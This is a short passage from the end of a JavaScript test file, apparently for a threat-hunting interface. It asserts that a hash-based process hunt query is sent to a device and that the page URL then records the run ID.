      query_ref: 'hunt:process_by_sha256',
      variables: { sha256: sha },
      target: { device_ids: ['d1'] },
    });
    await waitFor(() => expect(router.state.location.search).toContain('run=lr1'));
  });
});
